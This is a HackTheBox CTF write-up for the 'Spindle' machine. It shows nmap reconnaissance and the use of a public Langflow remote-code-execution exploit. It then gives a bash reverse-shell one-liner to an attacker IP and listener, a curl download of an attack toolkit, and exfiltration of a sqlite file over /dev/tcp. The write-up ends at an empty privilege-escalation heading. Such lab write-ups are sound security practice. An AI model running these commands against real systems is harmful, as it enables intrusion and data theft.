---
layout: post
title: "HackTheBox - Spindle"
date: 2026-12-08
category: "Security Practice｜HackTheBox｜Linux Machines"
tags: [HackTheBox, CTF, Linux, Write Up, Penetration Testing, Practice]
draft: false
toc: true
comments: true
published: true
---

# HackTheBox - Spindle

<!-- more -->

## nmap

```bash
$ nmap -p- -Pn --open 10.129.38.26
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-07 21:48 -0500
Nmap scan report for spindle.htb (10.129.38.26)
Host is up (0.31s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 60.91 seconds
$ nmap -p22,80 -sC -sV 10.129.38.26
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-07 21:56 -0500
Nmap scan report for spindle.htb (10.129.38.26)
Host is up (0.33s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.28.3 (Ubuntu)
|_http-title: Langflow
|_http-server-header: nginx/1.28.3 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 20.56 seconds
```

## Find version → searchsploit

```bash
$ searchsploit langflow
---------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                    |  Path
---------------------------------------------------------------------------------- ---------------------------------
Langflow  1.8.4 - Path Traversal to Remote Code Execution                         | multiple/webapps/52659.py
Langflow 1.10.0 - RCE                                                             | multiple/webapps/52675.py
Langflow 1.2.x - Remote Code Execution (RCE)                                      | multiple/webapps/52364.py
Langflow 1.3.0 -  Remote Code Execution (RCE)                                     | multiple/remote/52262.txt
Langflow 1.3.0 - Remote Code Execution                                            | multiple/webapps/52597.py
Langflow 1.9.0 - RCE                                                              | multiple/webapps/52627.py
---------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
Papers: No Results
```

![](/assets/posts/HackTheBox/Spindle-langflow-ver.png)

```bash
$ searchsploit -m 52675
$ echo '10.129.38.26 spindle.htb' | sudo tee -a /etc/hosts
$ python 52675.py -u http://spindle.htb -c 'whoami'
{'imports': {'errors': []}, 'function': {'errors': ['user\n']}}
```

## Reverse Shell

```bash
$ python 52675.py -u http://spindle.htb -c 'bash -c "bash -i >& /dev/tcp/10.10.17.234/4444 0>&1"'

# Kali Listener
$ rlwrap -cAr nc -nvlp 4444
user@952f7dc9f296:/app$ whoami
whoami
user
```

- 傳檔案
  ```bash
  $ curl -o AllTools.tar http://10.10.17.234/AllTools.tar
  $ tar xvf AllTools.tar
  $ cd AllTools
  ```
- Dump 檔案
  ```bash
  $ cat /tmp/langflow_flow_events/flow_events.sqlite > /dev/tcp/10.10.17.234/6666
  ```

## Recon → 提權
